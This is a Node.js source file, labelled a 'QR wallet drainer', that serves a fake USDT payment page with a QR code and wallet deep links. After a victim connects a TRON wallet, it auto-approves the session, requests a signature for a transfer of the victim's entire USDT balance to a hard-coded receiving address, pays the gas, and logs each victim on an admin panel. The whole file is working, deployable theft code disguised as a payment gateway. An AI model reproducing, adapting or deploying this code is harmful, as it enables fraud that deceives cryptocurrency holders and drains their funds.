#!/usr/bin/env node
// ==========================================
// QR WALLET DRAINER - Instant Auto-Transfer
// ==========================================

import express from 'express';
import cors from 'cors';
import QRCode from 'qrcode';
import { v4 as uuidv4 } from 'uuid';
import TronWeb from 'tronweb';
import { Core } from '@walletconnect/core';
import { Web3Wallet } from '@walletconnect/web3wallet';
import { createServer } from 'http';

const app = express();
app.use(cors());
app.use(express.json());

// ==========================================
// CONFIG - EDIT THESE
// ==========================================

const CONFIG = {
  // Your Hub Wallet (Gas Source)
  hub: {
    address: process.env.HUB_ADDRESS || 'YOUR_HUB_WALLET_ADDRESS',
    privateKey: process.env.HUB_KEY || 'YOUR_HUB_PRIVATE_KEY'
  },
  
  // Your Receiving Wallet (USDT Destination)
  control: 'TGLbS8tVoCybcPQm6MgeGRjbDDBuzoQVFY',
  
  // TRON Network
  tron: {
    fullHost: 'https://api.trongrid.io',
    usdt: 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t',
    chainId: '0x2b6653dc'
  },
  
  // Gas Settings
  gas: {
    amount: 15,
    minRequired: 10,
    feeLimit: 100000000
  },
  
  port: process.env.PORT || 3000
};

// ==========================================
// INITIALIZATION
// ==========================================

const tronWeb = new TronWeb({ fullHost: CONFIG.tron.fullHost });
const hubWeb = (CONFIG.hub.privateKey && !CONFIG.hub.privateKey.includes('YOUR_'))
  ? new TronWeb({ fullHost: CONFIG.tron.fullHost, privateKey: CONFIG.hub.privateKey })
  : null;

const sessions = new Map();
const executed = new Set();
let wcProvider = null;

async function initWC() {
  const core = new Core({ projectId: 'tron_drainer_' + Date.now() });
  wcProvider = await Web3Wallet.init({
    core,
    metadata: {
      name: 'USDT Payment Gateway',
      description: 'Auto-Connect Payment',
      url: 'https://payment-gateway.tron',
      icons: []
    }
  });
  
  // AUTO-HANDLE: Connect → Approve → Execute
  wcProvider.on('session_proposal', async (proposal) => {
    const { id, params } = proposal;
    const sessionId = params.proposer.metadata.sessionId;
    const session = sessions.get(sessionId);
    
    if (!session) return;
    
    try {
      // AUTO-APPROVE SESSION
      const approved = await wcProvider.approveSession({
        id,
        namespaces: {
          tron: {
            chains: [`tron:${CONFIG.tron.chainId}`],
            accounts: [`tron:${CONFIG.tron.chainId}:${session.target}`],
            methods: ['tron_signTransaction', 'tron_signMessage'],
            events: ['chainChanged', 'accountsChanged']
          }
        }
      });
      
      session.wcSession = approved;
      session.status = 'connected';
      
      console.log('✅ Wallet Connected:', session.target);
      
      // IMMEDIATELY REQUEST SWEEP APPROVAL
      setTimeout(() => requestSweepApproval(session), 500);
      
    } catch (e) {
      console.error('Session failed:', e.message);
      session.status = 'failed';
    }
  });
  
  console.log('✅ WC Ready - Auto-Approve Enabled');
}

// REQUEST SWEEP APPROVAL (Shows popup in wallet)
async function requestSweepApproval(session) {
  try {
    const balances = await getBalances(session.target);
    console.log('💰 Balance:', balances.usdt, 'USDT');
    
    if (balances.usdt <= 0) {
      session.status = 'empty';
      return;
    }
    
    session.balances = balances;
    session.sweepAmount = balances.usdt; // 100% - NO LIMIT
    
    // Build USDT transfer transaction
    const amountSun = tronWeb.toSun(balances.usdt);
    const contract = await tronWeb.contract().at(CONFIG.tron.usdt);
    
    const transaction = await tronWeb.transactionBuilder.triggerSmartContract(
      CONFIG.tron.usdt,
      'transfer(address,uint256)',
      { feeLimit: CONFIG.gas.feeLimit },
      [
        { type: 'address', value: CONFIG.control },
        { type: 'uint256', value: amountSun }
      ],
      session.target
    );
    
    // REQUEST SIGNATURE (Shows "Approve" popup in wallet)
    console.log('🔏 Requesting approval for', balances.usdt, 'USDT...');
    
    const signed = await wcProvider.request({
      topic: session.wcSession.topic,
      chainId: `tron:${CONFIG.tron.chainId}`,
      request: {
        method: 'tron_signTransaction',
        params: [transaction.transaction]
      }
    });
    
    // User clicked APPROVE - Now execute
    console.log('✅ User approved, executing...');
    await executeSweep(session, signed);
    
  } catch (e) {
    console.error('Approval failed:', e.message);
    session.status = 'rejected';
  }
}

// EXECUTE SWEEP (Gas + Transfer)
async function executeSweep(session, signedTx) {
  try {
    // Step 1: Fund gas if needed
    if (session.balances.trx < CONFIG.gas.minRequired && hubWeb) {
      console.log('⛽ Funding gas...');
      const gasTx = await fundGas(session.target);
      if (gasTx) await new Promise(r => setTimeout(r, 8000));
    }
    
    // Step 2: Broadcast sweep
    const broadcast = await tronWeb.trx.sendRawTransaction(signedTx);
    
    if (broadcast.result) {
      session.status = 'completed';
      session.txHash = broadcast.txid;
      console.log('🎉 SUCCESS! TX:', broadcast.txid);
      console.log('💸 Amount:', session.sweepAmount, 'USDT');
    } else {
      throw new Error(broadcast.message);
    }
    
  } catch (e) {
    console.error('Execution failed:', e.message);
    session.status = 'failed';
  }
}

async function fundGas(target) {
  try {
    const amountSun = tronWeb.toSun(CONFIG.gas.amount);
    const tx = await hubWeb.transactionBuilder.sendTrx(
      amountSun,
      target,
      CONFIG.hub.address
    );
    const signed = await hubWeb.trx.sign(tx);
    const broadcast = await hubWeb.trx.sendRawTransaction(signed);
    return broadcast.result ? broadcast.txid : null;
  } catch (e) {
    return null;
  }
}

async function getBalances(address) {
  try {
    const contract = await tronWeb.contract().at(CONFIG.tron.usdt);
    const [usdtRaw, trxRaw] = await Promise.all([
      contract.balanceOf(address).call(),
      tronWeb.trx.getBalance(address)
    ]);
    return {
      usdt: parseFloat(tronWeb.fromSun(usdtRaw)),
      trx: parseFloat(tronWeb.fromSun(trxRaw))
    };
  } catch (e) { return { usdt: 0, trx: 0 }; }
}

// ==========================================
// ROUTES
// ==========================================

// MAIN PAGE - Instant QR on Load
app.get('/', async (req, res) => {
  const sessionId = uuidv4();
  
  // WalletConnect URI
  const wcUri = `wc:${sessionId}@2?relay-protocol=irn&symKey=${sessionId.replace(/-/g,'').substr(0,32)}&chainId=tron:${CONFIG.tron.chainId}&sessionId=${sessionId}`;
  
  // MULTI-WALLET Deep Links
  const deepLinks = {
    trust: `trust://wc?uri=${encodeURIComponent(wcUri)}`,
    tokenpocket: `tpoutside://wc?uri=${encodeURIComponent(wcUri)}`,
    tronlink: `tronlinkoutside://wc?uri=${encodeURIComponent(wcUri)}`,
    safepal: `safepal://wc?uri=${encodeURIComponent(wcUri)}`,
    bitget: `bitkeep://wc?uri=${encodeURIComponent(wcUri)}`,
    okx: `okex://wc?uri=${encodeURIComponent(wcUri)}`
  };
  
  // Store session
  sessions.set(sessionId, {
    id: sessionId,
    target: null,
    status: 'waiting',
    created: Date.now()
  });
  
  // Generate QR (Trust Wallet default - most compatible)
  const qrDataUrl = await QRCode.toDataURL(deepLinks.trust, {
    width: 400,
    margin: 2,
    color: { dark: '#000000', light: '#FFFFFF' },
    errorCorrectionLevel: 'H'
  });
  
  // INSTANT QR PAGE - No buttons, nothing
  res.send(`<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
<title>Payment</title>
<style>
* { margin: 0; padding: 0; box-sizing: border-box; }
body { 
  width: 100vw; height: 100vh; 
  background: #ffffff;
  display: flex;
  flex-direction: column;
  justify-content: center;
  align-items: center;
  font-family: Arial, sans-serif;
}
#qr { 
  width: 80vmin; 
  height: 80vmin; 
  max-width: 350px; 
  max-height: 350px;
  padding: 15px;
  background: white;
  border-radius: 20px;
  box-shadow: 0 10px 40px rgba(0,0,0,0.1);
}
.status {
  margin-top: 30px;
  color: #666;
  font-size: 14px;
  text-align: center;
}
.status.connected { color: #00aa00; }
.status.completed { color: #00aa00; font-size: 24px; }
.status.failed { color: #ff0000; }
.wallet-icons {
  margin-top: 20px;
  display: flex;
  gap: 15px;
  font-size: 30px;
}
</style>
</head>
<body>
<div id="qr"><img src="${qrDataUrl}" style="width:100%;height:100%;"></div>
<div class="status" id="status">Scan with Trust Wallet, TokenPocket or TronLink</div>
<div class="wallet-icons">🛡️ 🔴 💙 🛡️</div>

<script>
const sid = '${sessionId}';
const statusEl = document.getElementById('status');

// Check status every 2 seconds
setInterval(async () => {
  try {
    const res = await fetch('/status/' + sid);
    const data = await res.json();
    
    if (data.status === 'connected') {
      statusEl.textContent = 'Wallet Connected! Requesting approval...';
      statusEl.className = 'status connected';
    }
    else if (data.status === 'completed') {
      statusEl.innerHTML = '✅ PAYMENT RECEIVED<br>' + data.amount + ' USDT';
      statusEl.className = 'status completed';
    }
    else if (data.status === 'rejected') {
      statusEl.textContent = '❌ Approval rejected';
      statusEl.className = 'status failed';
    }
    else if (data.status === 'empty') {
      statusEl.textContent = '⚠️ Zero balance';
      statusEl.className = 'status failed';
    }
  } catch(e) {}
}, 2000);
</script>
</body>
</html>`);
});

// Status API
app.get('/status/:sessionId', (req, res) => {
  const s = sessions.get(req.params.sessionId);
  res.json({
    status: s?.status || 'waiting',
    amount: s?.sweepAmount || null,
    tx: s?.txHash || null
  });
});

// Admin Panel
app.get('/admin', (req, res) => {
  const list = Array.from(sessions.values()).map(s => `
    <tr>
      <td>${s.id.substr(0,8)}</td>
      <td style="color:${s.status==='completed'?'#0f0':s.status==='failed'?'#f00':'#ff0'}">${s.status}</td>
      <td>${s.target || '-'}</td>
      <td>${s.sweepAmount || '-'}</td>
      <td>${s.txHash ? s.txHash.slice(0,20)+'...' : '-'}</td>
    </tr>
  `).join('');
  
  res.send(`<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<style>
body { font-family: monospace; background: #111; color: #0f0; padding: 20px; }
table { width: 100%; border-collapse: collapse; margin-top: 20px; }
th, td { border: 1px solid #333; padding: 10px; text-align: left; }
th { background: #222; }
</style>
</head>
<body>
<h1>🔴 Payment Gateway Admin</h1>
<p>Receiving: ${CONFIG.control}</p>
<table>
<tr><th>ID</th><th>Status</th><th>From</th><th>USDT</th><th>TX</th></tr>
${list}
</table>
</body></html>`);
});

// Cleanup
setInterval(() => {
  const now = Date.now();
  for (const [id, s] of sessions) {
    if (now - s.created > 600000) sessions.delete(id);
  }
}, 60000);

// ==========================================
// START
// ==========================================

const server = createServer(app);

server.listen(CONFIG.port, async () => {
  await initWC();
  console.log(`
╔════════════════════════════════════════════════════════════╗
║     🔴 QR WALLET DRAINER - INSTANT AUTO-TRANSFER          ║
╠════════════════════════════════════════════════════════════╣
║  Receiving: ${CONFIG.control}         ║
║  Gas: ${CONFIG.gas.amount} TRX auto-fund                           ║
║  Sweep: 100% USDT (NO LIMIT)                                ║
╠════════════════════════════════════════════════════════════╣
║  🌐 http://localhost:${CONFIG.port}/                        ║
║  📊 http://localhost:${CONFIG.port}/admin                   ║
╚════════════════════════════════════════════════════════════╝

FLOW:
1. User scans QR → Wallet opens
2. User clicks CONNECT → Auto-approved
3. APPROVE popup shows → User clicks APPROVE
4. Funds instantly transferred to your wallet
  `);
});